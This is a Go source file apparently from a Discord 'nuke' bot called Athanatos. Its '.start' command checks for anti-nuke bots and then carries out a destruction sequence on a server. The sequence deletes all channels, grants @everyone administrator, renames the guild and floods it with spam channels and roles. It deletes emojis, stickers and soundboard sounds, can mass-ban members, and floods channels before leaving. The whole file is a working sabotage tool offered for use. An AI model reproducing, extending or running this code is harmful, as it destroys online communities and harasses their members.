package commands

import (
	"Athanatos/core/bypass"
	"Athanatos/core/creating"
	"Athanatos/core/env_helper"
	"Athanatos/core/removing"
	"Athanatos/core/requests"
	"Athanatos/core/start_end"
	"Athanatos/core/utils"
	"fmt"
	"log"
	"sync"
	"time"

	"github.com/bwmarrin/discordgo"
)

var (
	usedCommands = make(map[string]struct{})

	queue = make(chan string, 100)
	mutex = &sync.Mutex{}

	botList  = []string{"Security", "Wick"}
	CountBot int
)

func Start(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}

	OWNER_ID := env_helper.Env.BOT_OWNER_ID
	MASSBAN := env_helper.Env.MASS_BAN
	NON_OWNERS_CAN_NUKE_BOOL := env_helper.Env.NON_OWNERS_CAN_NUKE
	CHANNELS_SPAM_CT := env_helper.Env.CHANNELS_SPAM_CT
	ROLES_SPAM_CT := env_helper.Env.ROLES_SPAM_CT

	if m.Content == ".start" || m.Content == ".s" {
		if m.Author.ID != OWNER_ID && !NON_OWNERS_CAN_NUKE_BOOL {
			fmt.Printf("Non-owner @%v (UID %v) attempted to use the .start sequence and denied.\n", m.Author.Username, m.Author.ID)
			if !env_helper.Env.SUPPRESS_INVALID_CREDS_MSG {
				err := s.ChannelMessageDelete(m.ChannelID, m.ID)
				if err != nil {
					log.Println("Failed to delete message:", err)
				} else {
					s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
				}
			}
			return
		}
		mutex.Lock()
		_, alreadyUsed := usedCommands[m.GuildID]
		if alreadyUsed {
			mutex.Unlock()
			s.ChannelMessageSend(
				m.ChannelID,
				"# Error!\n**The .start command has already been used on this server.**",
			)
			return
		}

		usedCommands[m.GuildID] = struct{}{}
		mutex.Unlock()

		queue <- m.GuildID
		requests.HandleQueue(s)

		botPerms := utils.BotPermissionInteger(s, m.GuildID)

		if botPerms&discordgo.PermissionAdministrator > 0 || botPerms&8192 > 0 { // if bot can delete message, delete it!
			s.ChannelMessageDelete(m.ChannelID, m.ID)
		}

		mutex.Lock()
		defer mutex.Unlock()

		botNicknames, err := bypass.GetBotNicks(s, m.GuildID)
		if err != nil {
			log.Fatal(err)
		}

		for _, nickname := range botNicknames {
			for _, botID := range botList {
				if nickname == botID {
					fmt.Println("Found ", nickname)
					CountBot++
				}
			}
		}

		if CountBot == 0 {
			fmt.Println("There are no antinuke bots.")
		} else {
			fmt.Println("There are", CountBot, "antinuke bot(s).")
			CountBot = 0
		}

		guild, _ := s.Guild(m.GuildID)

		fmt.Printf("Initializing nuke sequence on %s (%v) @ %v\n(Requested by @%v)\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:04.05"), m.Author.Username)

		start_end.Logs(s, m)

		channels, _ := s.GuildChannels(m.GuildID)
		creating.DeleteChannels(s, channels)

		if !env_helper.Env.MINIMIZE_PRINT {
			fmt.Println("[1/8] Channel destruction complete.")
		}

		go func() {
			creating.GiveEveryoneAdmin(s, m)
			creating.GuildRename(s, m)
			bypass.PhoneLock(s, m)
			if !env_helper.Env.MINIMIZE_PRINT {
				fmt.Println("[2/8] Guild renamed and phone locked.")
			}
		}()

		user, _ := s.User("@me")

		for i := 0; i < CHANNELS_SPAM_CT; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				creating.TextSpam(s, m, wg, user.Username, discordgo.EndpointUserAvatar(user.ID, user.Avatar))
			}()
		}
		wg.Wait()

		if !env_helper.Env.MINIMIZE_PRINT {
			fmt.Println("[3/8] Channel spam complete.")
		}

		creating.RuinExistingRoles(s, m)

		removing.EmojiDelete(s, m)
		removing.StickerDelete(s, m)
		removing.DeleteSoundboardSounds(s, m)

		if !env_helper.Env.MINIMIZE_PRINT {
			fmt.Println("[4/8] Roles, emojis, stickers, soundboard sounds deleted and roles edited.")
		}

		for i := 0; i < ROLES_SPAM_CT; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				creating.RolesSpam(s, m)
			}()
		}
		wg.Wait()

		if !env_helper.Env.MINIMIZE_PRINT {
			fmt.Println("[5/8] Roles spam complete.")
		}

		if MASSBAN {
			removing.MemberBan(s, m)
			if !env_helper.Env.MINIMIZE_PRINT {
				fmt.Println("[6/8] Mass ban complete.")
			}
		} else {
			if env_helper.Env.MINIMIZE_PRINT {
				fmt.Println("MASS_BAN is disabled, no mass ban initiated.")
			} else {
				fmt.Println("[6/8] MASS_BAN is disabled, no mass ban initiated.")
			}
		}

		removing.EmojiSpam(s, m)

		if !env_helper.Env.MINIMIZE_PRINT {
			fmt.Println("[7/8] Emoji spam done.")
		}

		start_end.InviteCreate(s, m)

		if !env_helper.Env.MINIMIZE_PRINT {
			fmt.Println("[8/8] Invite creating.")
		}

		channels, err = s.GuildChannels(m.GuildID)
		if err != nil {
			fmt.Println("Error getting guild channels: ", err)
		} else {
			for i := 0; i < 4; i++ {
				if utils.BotInGuild(s, m.GuildID) {
					creating.FloodExistingChannels(s, m, channels, "", discordgo.EndpointUserAvatar(user.ID, user.Avatar))
				} else {
					fmt.Println("Bot has been removed from the guild. Stopping channel flooding.")
					return
				}
			}
		}

		fmt.Printf("Finished nuke sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:04.05"))

		time.Sleep(1 * time.Second)

		go start_end.Leave(s, m)

	} else {
		return
	}

}
